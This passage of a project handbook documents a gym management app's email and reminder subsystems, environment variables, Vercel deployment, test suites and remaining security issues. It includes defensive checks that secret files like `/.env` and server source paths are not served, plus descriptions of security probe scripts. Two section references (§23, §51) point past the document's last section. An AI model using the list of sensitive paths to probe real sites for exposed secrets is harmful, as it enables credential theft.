| `resend` | `resend.provider.js` | Resend REST via axios | `RESEND_API_KEY`, `RESEND_FROM_EMAIL`, `RESEND_FROM_NAME`, `RESEND_REPLY_TO` |
| anything else | UNSUPPORTED stub | — | returns `UNSUPPORTED_PROVIDER` errors |

Auto-detection when `EMAIL_PROVIDER` is empty: Gmail credentials present → gmail, else Resend key present → resend, else gmail.

### 11.2 Templates (`email-templates.js`, 8 templates + aliases)

`FEE_REMINDER`, `FEE_OVERDUE`, `MEMBERSHIP_EXPIRY`, `MEMBERSHIP_EXPIRED`, `PAYMENT_CONFIRMATION`, `RECEIPT_EMAIL`, `WELCOME`, `CUSTOM`.
Aliases: `PAYMENT_RECEIPT`/`RECEIPT` → `RECEIPT_EMAIL`, `MEMBERSHIP_EXPIRING` → `MEMBERSHIP_EXPIRY`, `FEE_DUE` → `FEE_REMINDER`. Unknown keys fall back to `CUSTOM` (subject/message supplied by caller).

All templates are inline-styled HTML in the brand palette plus a plain-text alternative; every dynamic value is HTML-escaped.

### 11.3 Automatic triggers

| Trigger | Template | Where |
| :--- | :--- | :--- |
| Member created with email | `WELCOME` | `member.controller.create` (async `setImmediate`) |
| Payment recorded with email (unless `sendEmail:false`) | `RECEIPT_EMAIL` | `payment.controller.create` (async) |
| Admin reminder / bulk retry | `FEE_REMINDER`, `FEE_OVERDUE`, `MEMBERSHIP_EXPIRY`, `MEMBERSHIP_EXPIRED`, `CUSTOM` | `EmailClient.sendBulk` → `/api/email/bulk` |

Every send is recorded in `Messages` (and eligible bulk sends also write a `Reminders` row) with provider name, provider message id, status and error details.

---

## 12. SMS subsystem (MSG91, currently paused)

- `server/services/sms/msg91.provider.js` normalizes Indian numbers via `server/utils/phone.js` and calls MSG91's send API with `MSG91_AUTH_KEY`, `MSG91_SENDER_ID`, optional `MSG91_TEMPLATE_ID`.
- `server/routes/sms.routes.js` mounts a global gate: when `COMMUNICATION_TEST_MODE=email_only`, **every POST returns `200 {success:false, status:'PAUSED', code:'CHANNEL_PAUSED'}`** and `GET /api/sms/status` reports `paused`. Code and credentials stay intact so it can be switched on by changing one env var.
- The client-side channels (`ReminderEngine.sendSMS`, WhatsApp) are stubs: they exist for API compatibility but do not dispatch.

---

## 13. Reminder engine (client-orchestrated)

All reminder logic runs **in the browser**, driven by an admin action. There is no server-side job runner.

**Eligibility (`calculateEligibleFeeReminders`)**
Selects members with `pendingAmount > 0` **or** `feeStatus` in `Pending` / `Partial` / `Overdue` (helper `isFeeOutstanding`, so partial payers are included), then splits them into:
- `eligibleList` — has a valid email and no same-day reminder of that type/channel,
- `missingEmailList` — no/invalid email,
- `alreadySentList` — deduplicated by an existing `Reminders` row.

**Dedupe key:** `memberId + reminderType + targetDate (YYYY-MM-DD) + channel` — enforced both client-side (`GymDB.reminders.isDuplicate`) and authoritatively server-side in `/api/email/bulk`.

**Dispatch**
`sendEmail(member, type, date, message)` → `EmailClient.send` (single) or `sendBulkToSelected({members, type, customSubject, customMessage})` → `EmailClient.sendBulk` → `/api/email/bulk`.
Server renders the template, sends via the active provider, logs `Messages`, and writes a `Reminders` row (`status: SENT`, `campaignId`, `targetDate`).

**Campaign tooling**
`generateCampaignId(prefix, date)` → `CAMP_<PREFIX>_<YYYY-MM-DD>_<base36>`. `retryFailedCampaign(campaignId)` re-sends only the failed recipients of a previous campaign.
Bulk response: `{ success, status:'COMPLETED', campaignId, summary:{totalRequested, sentCount, failedCount, skippedCount}, results[], skipped[] }`.

**Expiry reminders**
The Fees page exposes an **⏳ Expiry Reminders** action: it reads `reminderThresholdDays` from Settings (default 7), selects members whose `expiryDate` falls inside that window and who have a valid email, confirms the count, then sends the `MEMBERSHIP_EXPIRY` template through the same bulk endpoint (dry-run count first, per-outcome summary after).

**Note:** automatic day-based rules (`reminderRules.feeDueDays`, `expiringDays`) are stored in Settings and used by the UI to pre-filter what is due, but nothing fires on its own — including the expiry action above, which is one click, not a job.

### 13.1 Automatic reminders — not implemented

There is no cron entry in `vercel.json` and no queue: **no reminder is ever sent without an administrator clicking something.** Do not describe automatic reminders as a feature.

What does exist is a prepared, inert endpoint for a future scheduler:

- `POST /api/internal/reminders/run` (`server/routes/internal.routes.js`).
- It answers **404** unless `REMINDER_AUTOMATION_ENABLED=true` **and** `REMINDER_CRON_TOKEN` is at least 32 characters, so an unconfigured deployment exposes nothing.
- Callers must present `Authorization: Bearer <REMINDER_CRON_TOKEN>`, compared with `crypto.timingSafeEqual`.
- Selection rules (`buildCandidates`) are pure functions with tests: fee due in 7/3/0 days, fee overdue, membership expiring in 7/3/1/0 days, membership expired.
- Idempotency: a claim row `${template}-${memberId}-${YYYY-MM-DD}` is written to `Reminders` before dispatch, so a re-run on the same day sends nothing twice. `MAX_PER_RUN = 25` bounds each run.
- Enabling it additionally requires the Vercel **Hobby** cron limits to be acceptable (one invocation per day), an owner decision to send mail unattended, and the provider credentials in the same environment.

The endpoint refuses to run when `REMINDER_CRON_TOKEN` is short: add the two variables only when the owner has approved unattended email.

---

## 14. Configuration and environment variables

Variables are read from the repo-root `.env` (and `server/.env` as a secondary path). On Vercel they must be set in **Project → Settings → Environment Variables**; `.env` files are git-ignored and never uploaded.

| Variable | Required | Default | Purpose |
| :--- | :---: | :--- | :--- |
| `NODE_ENV` | recommended | `development` | `production` enables HTTPS redirect, secure cookies and the hard failure when Sheets is unconfigured |
| `PORT` | no | `5000` | Local listener (Vercel injects its own) |
| `SESSION_SECRET` | **strongly recommended** | derived from Google creds | JWT signing key. The code enforces ≥16 characters; use ≥32 random characters in production. Without it a deterministic key is derived from the Google credentials and a warning is logged |
| `GOOGLE_SHEETS_ENABLED` | no | `true` | `false` forces the local fallback (development/testing only) |
| `GOOGLE_SHEETS_SPREADSHEET_ID` | yes (prod) | — | Spreadsheet containing all worksheets |
| `GOOGLE_SERVICE_ACCOUNT_EMAIL` | yes (prod) | — | Service-account email (must be shared as Editor on the sheet) |
| `GOOGLE_PRIVATE_KEY` | yes (prod) | — | Service-account private key; literal `\n` and real newlines both work |
| `GOOGLE_SERVICE_ACCOUNT_KEY_PATH` | alternative | — | Path to a local key JSON (used in development) |
| `SHEETS_CACHE_TTL_MS` | no | 60000 local / 2000 on Vercel | Read-cache TTL; raise to protect quota |
| `ALLOWED_ORIGINS` | no | localhost + Vercel URLs | Extra CORS origins, comma-separated |
| `EMAIL_PROVIDER` | no | auto | `gmail` or `resend` |
| `GMAIL_SMTP_USER` / `GMAIL_SMTP_APP_PASSWORD` | for gmail | — | Gmail address + 16-char App Password (2FA required) |
| `GMAIL_SMTP_HOST` / `GMAIL_SMTP_PORT` / `GMAIL_SMTP_SECURE` | no | `smtp.gmail.com` / `465` / `true` | SMTP transport |
| `EMAIL_FROM_NAME` / `EMAIL_REPLY_TO` | no | Fitness Club Tarsadi / sender | Display name and reply-to |
| `RESEND_API_KEY` / `RESEND_FROM_EMAIL` / `RESEND_FROM_NAME` / `RESEND_REPLY_TO` | for resend | — | Resend transport |
| `COMMUNICATION_TEST_MODE` | no | *(unset = live)* | Set `email_only` to pause every SMS POST |
| `MSG91_AUTH_KEY` / `MSG91_SENDER_ID` / `MSG91_TEMPLATE_ID` | for SMS | — | MSG91 credentials |
| `ADMIN_INITIAL_USERNAME` / `ADMIN_INITIAL_PASSWORD` | first init only | — | Seed account used by the setup scripts; **never** the production password |

`.env.example` at the repo root is the canonical template. `scripts/sync-vercel-env.js` pushes local values + the service-account key into the linked Vercel project (see §16).

---

## 15. Local development

```bash
# 1. Install (root package is the one that runs the server)
npm install

# 2. Configure
copy .env.example .env        # Windows
# fill Google Sheets + email values; set NODE_ENV=development to allow the JSON fallback

# 3. First-time database (creates the 8 worksheets + headers)
npm run init:sheets

# 4. Create / reset the admin account (bcrypt hash written to AdminUsers)
node scripts/create-admin.js <username> "<StrongPassword@2026>" "Super Admin"

# 5. Run
npm start                     # http://localhost:5000  (server/server.js)
```

- Open the public site at `http://localhost:5000/` and the portal at `http://localhost:5000/admin/login.html`.
- `node_modules` also exists inside `server/`; if you prefer running from there use `cd server; npm run dev` (nodemon) — but install both dependency sets first.
- Without Sheets credentials and with `NODE_ENV != production`, `LocalFileService` writes to `data/db.json` (seeded with the 4 default plans and default `gymInfo`/`reminderRules`). On Vercel it would use `/tmp` — never rely on that for persistence.
- Business data lives **only** on the server/Sheets; clearing browser storage is safe.

Useful local checks:

```bash
curl http://localhost:5000/api/health
curl -i -X POST http://localhost:5000/api/auth/login -H "Content-Type: application/json" \
     -d "{\"username\":\"admin\",\"password\":\"<password>\"}"
curl http://localhost:5000/api/sync/all -H "Cookie: gym_session=<token>"
npm test                      # node tests/run-tests.js (isolated, 54 assertions)
```

---

## 16. Deployment (Vercel)

### 16.1 Topology

- Static files (HTML/CSS/JS/assets) → Vercel CDN.
- `/api/*` → rewritten to `api/index.js`, which exports the Express app as a serverless function (Node runtime).
- `vercel.json` also provides: `/admin` → `/admin/login.html` redirect, global security headers, `no-store` for `/admin/*.html`, and long-lived caching for `/css|/js|/assets|/images`.

### 16.2 Required production environment variables

`NODE_ENV=production`, `SESSION_SECRET`, `GOOGLE_SHEETS_SPREADSHEET_ID`, `GOOGLE_SERVICE_ACCOUNT_EMAIL`, `GOOGLE_PRIVATE_KEY`, the chosen email provider block (`GMAIL_SMTP_*` or `RESEND_*`), and optionally `ALLOWED_ORIGINS`, `COMMUNICATION_TEST_MODE`, `MSG91_*`.

**Critical:** in production the database factory throws if Sheets credentials are missing — the API returns 5xx rather than silently using a JSON file. If login or dashboards fail right after a deploy, check the Vercel env vars first (`scripts/sync-vercel-env.js` exists precisely because of this failure mode).

### 16.3 Deploy flow

```bash
git add . && git commit -m "..." && git push origin main      # Git-triggered deploy
# or
npx vercel --prod                                              # CLI deploy
node scripts/sync-vercel-env.js                                # push .env + service account → Vercel
npx vercel --prod                                              # redeploy so new env vars apply
```

### 16.4 Post-deploy verification checklist

1. `GET /api/health` → `status: healthy`, `provider: GOOGLE_SHEETS`.
2. Log in at `/admin/login.html`; dashboard shows real members (not zeros).
3. `GET /api/health/database` (logged in) → `isProductionReady: true`, `status: HEALTHY`.
4. `/admin/settings.html` → "Check Database Health" button renders green.
5. Submit the public inquiry form → row appears in `Inquiries` and in `/admin/inquiries.html`.
6. Record a test payment → receipt row, member balance updated, receipt email (if member has email).
7. Send a test email from Settings (or `POST /api/email/test`).
8. `node scripts/verify-live-crud.js` / `node scripts/verify-google-sheets.js` (local, pointed at prod credentials).

### 16.5 Custom domain

Vercel → Settings → Domains → add `j3fitnessstudio.com` (or the client's domain), then add the DNS `A`/`CNAME` records at the registrar. Vercel issues and renews the certificate. No code change is required (same-host CORS already allows it).

---

## 17. CLI scripts

### 17.1 Root `scripts/`

| Script | Purpose | Safe to run in prod? |
| :--- | :--- | :--- |
| `initialize-google-sheet.js` | Create the worksheets + header rows (`npm run init:sheets`); also appends any header missing from an existing sheet | Yes (idempotent, additive) |
| `migrate-schema.js` | Append missing worksheet headers at the **end** of the header row (`npm run migrate:schema`; dry-run unless `--apply`) | Yes — adds columns, never reorders or removes |
| `backup-database.js` | Dump every worksheet to `backups/db-<timestamp>.json` (`npm run db:backup`). Contains personal data; `backups/` is git-ignored | Read-only |
| `verify-deployment.js` | Verify the **deployed** site: public pages, health, admin gating, sensitive paths, headers, CSRF, a real admin login and every admin page; `--browser` adds headless Chrome + screenshots (`npm run verify:live`) | Read-only |
| `verify-dist.js` | Re-assert the publish allow-list on the built `dist/` (`npm run verify:dist`) | Read-only |
| `check-tracked-credentials.js` | Fail if the Git index contains a credential-shaped path (`npm run verify:tracked`) | Read-only |
| `build-static.js` | Produce the deployable `dist/` from the allow-list; exits non-zero if a forbidden path leaks (`npm run build`) | Read-only |
| `migrate-existing-data.js` | Migrate `data/db.json` → Sheets with ID/financial normalization (`npm run migrate:data`) | One-off only |
| `create-admin.js` | Create/reset an admin with a bcrypt hash (`npm run admin:create`) | Yes |
| `reset-admin-password.js` | Reset a password to a generated/typed value; `--out <file>` writes the generated password to a file (mode 0600) instead of printing it | Yes |
| `clean-database.js` | Remove test/dummy members + payments + inquiries, keep plans, settings, admin. Creates a timestamped backup first, **requires `--confirm`** | Destructive, intentional |
| `sync-vercel-env.js` | Push `.env` + service-account key into the linked Vercel project | Yes (writes config, no data) |
| `verify-google-sheets.js` | Live connection/auth/worksheet/CRUD diagnostics | Read-only |
| `verify-live-crud.js` | End-to-end CRUD against the live database | Writes test rows |
| `test-audit.js`, `test-advanced-security.js`, `verify-all-security.js` | HTTP security/audit probes (headers, auth, path blocking) against a running server | Read-only |
| `run-browser-tests.js` | Puppeteer-core responsive QA across 7 breakpoints, screenshots into `screenshots/` | Read-only |
| `prepare-client-demo.js` | One-off demo-data preparation | One-off |
| `remove-attendance-sheet.js` | One-off removal of the legacy attendance worksheet | One-off, already applied |

### 17.2 `server/scripts/`

These are invoked from the **repo root** through the root scripts; they are not a separate install.

| Script | Purpose | Root command |
| :--- | :--- | :--- |
| `reset-db.js` | Reset the local JSON database to a clean state | `npm run db:reset` |
| `seed-test-users.js` | Seed realistic test members from `data/test-users.json` (duplicate-protected) | `npm run seed:test` |

---

## 18. Testing and verification

### 18.1 `npm test` — the isolated suite

`tests/run-tests.js` is a zero-dependency runner (no Jest, Mocha or assertion library). It forces `NODE_ENV=test` and `GOOGLE_SHEETS_ENABLED=false`, redirects `LOCAL_DB_PATH` to a temporary JSON file so the real `data/db.json` is never touched, stubs the email provider through `require.cache` so nothing can leave the machine, boots the Express app in-process and drives it with `fetch`.

| File | Covers |
| :--- | :--- |
| `tests/finance.test.js` | Ledger arithmetic, `addMonthsClamped`, IST rollover, status derivation, overpayment and credit rules |
| `tests/validation.test.js` | Field allow-lists, formula-injection sanitising, CSV escaping, money and date parsers |
| `tests/api.test.js` | Login/logout, RBAC, admin-page protection, health, member/payment/inquiry/plan CRUD, duplicate and overpayment rejections, bulk-email cap, header/CSP assertions |

Current result: **54 assertions, 0 failures** (three consecutive clean runs). The suite includes durable-auth cases (deactivation, password change, persisted lockout, role state), response-hygiene cases (`_rowNumber` never leaves the server), a CSRF/origin case, three concurrency cases (six simultaneous payments, identical idempotency keys, three simultaneous renewals), two static XSS cases and two reminder-rule cases. One assertion proves zero outbound email was attempted.

### 18.2 Browser verification

```bash
node scripts/run-browser-tests.js          # full sweep, verbose
node scripts/run-browser-tests.js --quiet  # failures only
```

It pins `LOCAL_DB_PATH` to a temp file, forces Google Sheets off, stubs the email provider, creates synthetic plans/members/payments/inquiries and a randomly generated admin account, then drives headless Chrome.

| Scope | What is checked |
| :--- | :--- |
| 17 pages × 7 viewports (320, 375, 425, 768, 1024, 1440, 1920) | HTTP status, horizontal overflow, `document.title`, duplicate element ids, broken images, empty render, console errors, failed/4xx/5xx requests, admin sidebar presence |
| Workflows (24 checks) | contact-form submit, FAQ accordion, gallery filter + lightbox + WebP delivery, mobile drawer, sign-in rejection + success, dashboard + authenticated API, member table + search, member creation, fee payment, receipt modal, reminder composer (no send), inquiry status change, settings save, receipt endpoint, logout |

Latest run: **143 passed, 0 failed, 0 skipped**, 119 screenshots in `screenshots/verify-latest/<width>/`, machine-readable results in `screenshots/verify-latest/summary.json`. Two real defects were found this way and fixed: Helmet 8 silently blocked every inline handler (`script-src-attr 'none'`), and `index.html` shipped a hamburger with no script bound to it.

### 18.3 Verifying the deployed site

```bash
npm run verify:live                          # HTTP + real admin login, read-only
node scripts/verify-deployment.js --browser  # adds headless Chrome + screenshots
node scripts/verify-deployment.js --url https://<preview-or-custom-domain>
```

It reads the administrator password from `J3_ADMIN_PASSWORD` or from the git-ignored `admin-credentials.txt`, never prints it, and checks: six public pages and their content, `robots.txt`/`sitemap.xml`, `/api/health`, the login page, admin gating without a session (expect 302), an unknown path (expect a real `404`, not a `200` soft-404), sensitive paths (`/audit/**`, `/.env`, `/server/**`, `/package.json`, `/scripts/**` → `404` **and** the body must not contain the file), CSP and the other security headers, a cross-origin write being rejected with 403, a successful sign-in, every read API, all 10 admin pages, logout, and session death after logout. `--browser` then walks the same site with headless Chrome at 1440 px and 375 px, capturing console errors, failed requests and screenshots into `screenshots/verify-deployed/`.

Machine-readable results land in `audit/deployment-verification.json` (git-ignored). Run it after **every** deployment — a green build is not proof that the deployment works.

### 18.4 Other verification commands

- `npm run test:integration` → the legacy `server/tests/test-suite.js` HTTP suite. It aborts unless `TEST_ADMIN_USERNAME` / `TEST_ADMIN_PASSWORD` are supplied and refuses to run when it detects production credentials.
- Security probes: `scripts/test-audit.js`, `scripts/test-advanced-security.js`, `scripts/verify-all-security.js` (need a server on `localhost:5000`).
- Data: `scripts/verify-google-sheets.js`, `scripts/verify-live-crud.js` (the second writes test rows — point it at a scratch spreadsheet).
- Responsive: `scripts/run-browser-tests.js` (Chrome + `puppeteer-core`, screenshots into `screenshots/verify-latest/`). It needs a local Chrome/Edge binary; when none is found it records the limitation and exits 0 instead of pretending to pass.
- Build assertion: `npm run build` fails if `server/`, `audit/`, `docs/`, `scripts/`, `data/`, `.env` or any `*.md` reaches `dist/`; `npm run verify:dist` re-asserts the same allow-list on the produced directory.

Manual smoke path (every module): login → create member → partial payment → remaining payment → receipt print + email → renewal → plan edit → public inquiry → convert inquiry → bulk fee reminder → expiry reminder → reports CSV → backup download → database health → change password → logout.

Known gaps: `js/*` modules have no unit tests (they are covered indirectly by the browser sweep), there is no dedicated test spreadsheet, and CI cannot run the browser sweep because no browser is installed on the runner.

---

## 19. Residual issues and technical debt

Re-verified against the source after the remediation pass. The per-finding table with status, evidence and residual risk is `audit/IMPLEMENTATION_TRACKER.md`; this section is the operator summary.

**Current rollup (tracker §11.4): 83 tracked findings — 64 fixed and verified, 4 already resolved, 5 owner decisions (`SEC-05`, `SEC-14`, `FIN-08`, `FIN-07`, `DEP-06`) and 10 documented residuals (listed at the end of this section).** The two rows that were *awaiting production verification* (`SEC-02` password rotation, `DB-01` schema apply) were closed on 2026-12-12 with owner approval: the administrator password was rotated and the three missing headers (`Members.advanceCredit`, `AdminUsers.sessionVersion`, `AdminUsers.lockedUntil`) were appended to the live spreadsheet after a full backup and a zero-difference data comparison. The two findings added afterwards, `DEP-07` (unknown URLs answered HTTP 200) and `SEC-20` (`api/index.js` was downloadable), were found by verifying the live alias and are both fixed and re-verified against production.

### 19.1 Closed by the remediation pass

| Was | Now |
| :--- | :--- |
| `/admin/*.html` was served unauthenticated because Express middleware never runs for CDN files | Admin pages are excluded from `dist/` and served by the function only after `getSession()` — anonymous requests get a 302 to the login page, tampered cookies included |
| The deployed site published `server/`, `scripts/`, `docs/`, `audit/`, root `*.md` and `.env` | `npm run build` copies an explicit allow-list into `dist/` and exits non-zero if a forbidden path leaks |
| Two conflicting `package.json` files; `server/` was missing `jsonwebtoken`/`nodemailer` | One authoritative root manifest; `server/package.json` is a pointer with no dependencies and no scripts |
| Optimistic `GymDB` fallbacks displayed records that were never saved | `apiRequest` throws a typed `ApiError`; every mutator awaits the server and surfaces the failure instead of inventing a row |
| `advanceCredit` was written but not persisted (no column in `SHEET_HEADERS`) | Column appended **last** in `SHEET_HEADERS`; `npm run migrate:schema` adds it idempotently (dry-run by default) |
| Balance updated before the receipt row existed, leaving orphan receipts | Receipt-first, then reconcile the member from the ledger, compensating delete + 503 if reconciliation fails |
| Members never became `Expired`; `MEMBERSHIP_EXPIRY` emails were unreachable | Status derived on read (`finance.memberView`) and an **Expiry Reminders** action added to the Fees page |
| Client-supplied `paidAmount`, `feeStatus`, `advanceCredit`, `id` were writable | Field allow-lists (`memberPatch`, `paymentPatch`, `inquiryPatch`, `planPatch`) drop unknown/financial keys |
| CSV and Sheets cells were open to formula injection | `csvCell()` and `sanitizeCell()` neutralise `= + - @ tab CR` before data reaches a spreadsheet or a downloaded file |
| Public pricing was hard-coded in `membership.html` | The public grid renders `GET /api/memberships` (bundled list is first-paint only) |
| No SEO/social metadata, no crawler rules | Canonical, Open Graph, Twitter card, `theme-color`, `LocalBusiness` JSON-LD, `robots.txt`, `sitemap.xml` |
| Google Fonts loaded by `@import` inside `style.css` (serial CSS→CSS request) | A `<link rel="stylesheet">` after two `preconnect` hints in every document head |

### 19.2 Closed in the final remediation pass

| Was (numbered as in the previous revision of this file) | Now |
| :--- | :--- |
| 1 — per-instance revocation, lockout resets on cold start | `AdminUsers.sessionVersion` + `lockedUntil` columns; the middleware compares version **and** role on every non-GET request and every `/admin/` page load, with a 30-second per-instance state cache and fail-open only while the database itself is unreachable |
| 4 — `_rowNumber` returned to clients | A `res.json` middleware on `/api` strips `_rowNumber` (and any future internal field) from every response |
| 5 — no CSRF token | SameSite=Lax cookies **plus** an Origin allow-list enforced on POST/PUT/PATCH/DELETE; cross-origin state changes get `403 ORIGIN_NOT_ALLOWED` |
| 6 — 500 responses echoed `err.message` | Member, payment, inquiry, settings and membership controllers return a generic message plus a stable `code`; the real error stays in the server log |
| 2 — Sheets is not transactional, duplicate IDs under concurrency | ID allocation moved **inside** the per-sheet write queue (`data.id → memberId → generateUniqueId`); receipts, renewals and payments are serialised by in-flight guards and a deterministic renewal reference gives a durable duplicate check; six-way and three-way concurrency tests pass |
| 3 — row ceiling and soft deletes | Reads use open-ended `A2:Z` ranges (no 9 999-row cap); batch reads are combined per request; writes retry with bounded exponential backoff and jitter |
| 9 — inline handlers keep `unsafe-inline` in the CSP | Still true, but the injection class is closed: every value interpolated into a handler goes through `jsArg()` (JSON literal + HTML escaping), with a static regression test that fails the build if a quoted interpolation returns. Handler removal remains the follow-up |
| 10 — no CI | `.github/workflows/ci.yml` installs, syntax-checks, tests, builds, verifies the dist allow-list and runs `npm run verify:tracked` (a Git-index credential gate). It never deploys |
| 11 — image weight | Three PNGs (2 492.5 KB) now ship with WebP siblings (368.5 KB, −85.2 %); `gallery.html` serves them through `<picture>` with the PNG as fallback |
| 14 — stale root `.md` reports | Archived to `audit/archive/`; this README is the only document in the repository root |

### 19.3 Still open (accepted, owner-blocked, or genuinely unresolvable here)

1. **Google Sheets is not a transaction engine (medium).** Every write is still read-then-write. The per-instance write queue, in-flight guards, id allocation inside the queue and ledger-derived balances make the observed failure modes impossible in a single instance and very unlikely across instances, but they are not a transaction. Cross-instance concurrent edits to the *same* member can still interleave.
2. **Per-instance caches (low).** The 30-second user-state cache and the 60 s/2 s sheet read cache mean a revocation can lag up to 30 s on another warm instance, and a fresh read is required on money paths (which is why they pass `{ fresh: true }`).
3. **Inline event handlers (low).** 48 `on*=` attributes remain across 17 pages, so `script-src-attr 'unsafe-inline'` is still required. Removing them alone would buy **nothing**, because every page also carries an inline `<script>` block (26 blocks across 17 pages) that forces `script-src 'unsafe-inline'` anyway. A real CSP without `unsafe-inline` means externalising all 26 blocks into `.js` files and switching to per-response nonces — a front-end re-architecture, not a remediation step. What actually prevents XSS today is escaping at every sink (`escapeHtml` for HTML context, `jsArg()` for attribute/JS context) plus the static regression test that fails if a quoted interpolation reappears.
4. **Receipts are hard-deleted (low, owner decision).** No `Voided` status, so reports cannot reconstruct a reversed payment. Changing this changes report semantics — see §20.1.
5. **No GST/tax columns (owner decision).** Adding empty columns would imply functionality that does not exist — see §20.1.
6. **No scheduler (accepted).** Status is derived at read time; the sheet never stores `Expired`. Automatic reminders stay disabled until the owner approves unattended email (§13.1).
7. **Preview deployments isolate no database (medium).** Preview builds have no service-account credentials, so they run without a database or must share production. Scoping credentials per environment is a Vercel dashboard action — see §20.1.
8. **No admin-user management UI or audit-log UI (low).** Accounts are provisioned by CLI (`npm run admin:create`), which also bumps `sessionVersion`.
9. **Credential file in the tree (high if it leaks).** `server/config/google-service-account.json` is real and git-ignored. Never commit it, never move it under `assets/`, rotate it if it ever leaves the machine.
10. **Browser sweep needs a local browser.** It cannot run in the current CI image; it records that limitation rather than claiming success.

---

## 20. Decision guide — what to do next

### 20.1 Owner decisions required before "done"

None of these is a code change: each needs a human with credentials or a business call. Nothing below has been executed.

| # | Decision | Existing behaviour | Options | Advantages | Disadvantages | Recommendation | Effect on existing data | Blocks deployment? |
| :---: | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :---: |
| 1 | **Rotate the production admin password** | The historical literal is in git history and was used for the live deployment | (a) rotate now via `npm run admin:reset-password`; (b) leave it | Removes the only credential exposure that cannot be fixed in code | The current session signs out; the new password must reach whoever runs the desk | **(a) rotate before the next deploy** | `AdminUsers.passwordHash` and `sessionVersion` change; no member, payment or receipt row is touched | **Yes** |
| 2 | **Set `SESSION_SECRET`** (≥32 random chars) in Vercel | Unset, so a key derived from Google credentials is used | (a) set a dedicated secret; (b) keep the derived key | Independent rotation lever; rotating it invalidates every session at once | One forced re-login | **(a) set it, then rotate it with the password** | None | **Yes** |
| 3 | **GST / tax handling** | No tax columns, no tax arithmetic, no tax line on the receipt. Prices are treated as the full amount payable | (a) keep tax-free and label receipts as such; (b) add read-only `taxAmount` / `taxRate` columns that store a declared split of the same total, with no calculation performed by the app; (c) implement real tax computation and a tax invoice template | (a) zero risk, matches current practice; (b) makes records *reportable* without pretending the app computes tax; (c) legally complete if you are registered | (b) and (c) both require you to state the rule that applies to your registration, and (c) also requires invoice numbering rules and a filing workflow | **(a) or (b) now; (c) only with a written tax rule from the owner/accountant** | (b) appends empty columns (additive, idempotent, safe to re-run); (a) none; (c) changes every receipt, report and export | No — but (c) must be decided before any tax invoice is issued |
| 4 | **Receipt voiding vs deletion** | Deleting a payment removes the ledger row; member balances are then recomputed from the remaining ledger. Reports cannot show that a payment was reversed | (a) keep hard delete; (b) add a `Voided` status plus `voidedAt` / `voidReason`: the row stays, is excluded from revenue and balances, and a reversal note is written; (c) delete only with a mandatory written reason captured in `Messages`/notes | (b) preserves an audit trail and makes revenue reconstruction possible; (c) is cheap but not queryable | (b) changes report semantics (revenue = non-voided rows), needs a UI for void, and the historical rows have no status value; (c) does not protect against later disputes | **(b), as a separately approved change** — it is a semantic change, not a bug fix | (b) appends `status` values only (the column already exists); no row is deleted, so it is reversible | No, unless you need an auditable reversal trail before launch |
| 5 | **Preview database configuration** | Preview deployments carry no service-account credentials, so they either fail health checks or would have to share production | (a) leave previews data-less; (b) scope a separate service account + a copy spreadsheet to the Preview environment; (c) drop preview deployments entirely | (b) lets you test against realistic data without touching production rows; (c) removes the exposure surface | (b) needs a second spreadsheet, a second key and a sync habit, or previews drift; (a) makes previews useless for money flows | **(a) now, (b) if previews become part of the workflow** | None under (a); (b) creates a separate dataset | No |
| 6 | **Run `npm run migrate:schema -- --apply` once** against production | `Members.advanceCredit` and the two `AdminUsers` columns may be missing, so advance credit and durable locks would not persist | (a) dry-run, back up, then apply; (b) skip and let the first write create a headerless column | (a) is additive, idempotent and reversible by restoring the copy; (b) is not detectable afterwards | (a) writes to the live header row | **(a), after taking a spreadsheet copy** — see §51 for the exact sequence | Only header cells are appended; no data cell is modified | **Yes** (advance credit and durable lockout silently degrade without it) |
| 7 | **Approve the `dist` build and deploy it** | The live deployment predates every fix in this pass | (a) deploy after items 1, 2, 6; (b) stay on the current build | (a) closes the published-source, unauthenticated-admin and CSP defects | (a) changes production behaviour and needs a post-deploy smoke test | **(a)** | None (static files and functions only) | — |

### 20.2 Engineering backlog, in the order I would spend the money

| Priority | Work item | Why it matters | Effort |
| :---: | :--- | :--- | :---: |
| 1 | **Strict CSP**: externalise the 26 inline `<script>` blocks and the 48 `on*=` attributes into `.js` files, then switch to nonces and drop `'unsafe-inline'` from `script-src`/`script-src-attr` | The injection class is already closed with `jsArg()`, so this is defence-in-depth. Doing the attributes alone would change nothing while the inline blocks remain | L |
| 2 | **Admin-user management UI + audit log** | Needed the moment a second person logs in; accounts are CLI-only and nothing records who changed what | M–L |
| 3 | **Void workflow** (owner decision 4) | Makes reversals auditable instead of destructive | M |
| 4 | **Per-page data loading** instead of one `/api/sync/all` | Cuts first-load payload as the member list grows | M |
| 5 | **Browser sweep in CI** (install Chrome in the runner) | Turns 143 browser checks into a gate; today they run locally only | S–M |
| 6 | **Member self-service portal** (plan, dues, downloadable receipts) | Removes phone traffic; needs its own auth story | L |
| 7 | **Attendance / check-in re-introduction** | Was removed deliberately — only with explicit owner approval | L |
| 8 | **Migrate off Google Sheets** (Postgres/Supabase) | Only when rows approach the practical ceiling or a second branch appears | L |

**Sequencing:** §20.1 items 1, 2, 6 and 7 are prerequisites for going live with this build. Everything in §20.2 is post-launch.

### 20.3 What is already done and must not be re-done

`npm test` (54) and the browser sweep (143) are green; the build allow-list is verified; the migration script is dry-run by default; the security fixes listed in §19.2 are in the tree. Do not "fix" them again, and do not weaken a control to make a test pass.

---

## 21. Glossary

| Term | Meaning |
| :--- | :--- |
| **GymDB** | Browser-side repository (`js/db.js`) holding the in-memory mirror of all worksheets |
| **Worksheet** | One Google Sheets tab = one entity table (`Members`, `Payments`, …) |
| **Receipt / RCP** | A payment row; also the printable receipt document |
| **Pending amount** | `feeAmount - paidAmount` (never negative) |
| **Advance credit** | Amount paid beyond current dues, persisted as `advanceCredit` on the `Members` sheet (see §23) |
| **Renewal** | Extending the plan from the current expiry (or today) and adding the renewal fee to dues |
| **Campaign** | A batch of reminder emails sharing a `campaignId` |
| **Provider** | Active database engine (`GOOGLE_SHEETS` / `LOCAL_FALLBACK`) or communication vendor (`GMAIL_SMTP` / `RESEND` / `MSG91`) |
| **JTI** | Unique JWT id used for in-memory revocation |
| **No-store** | `Cache-Control` that forbids browser/proxy caching (used for all API and admin responses) |

---

## 22. Maintenance rules for this document

1. This README is the **only** project handbook. When behaviour changes, update the matching section in the same commit.
2. Never add credentials, tokens, app passwords or the production admin password here.
3. When a feature is removed, delete its rows from §10/§17 and add a line to the "Removed" note in §4.
4. When a worksheet column changes, update §6 **and** `server/config/constants.js`, then re-run `npm run init:sheets`.
5. When an issue in §19.2 is fixed, move its row into §19.1 with the evidence that proves it — keep the finding, never delete the history.
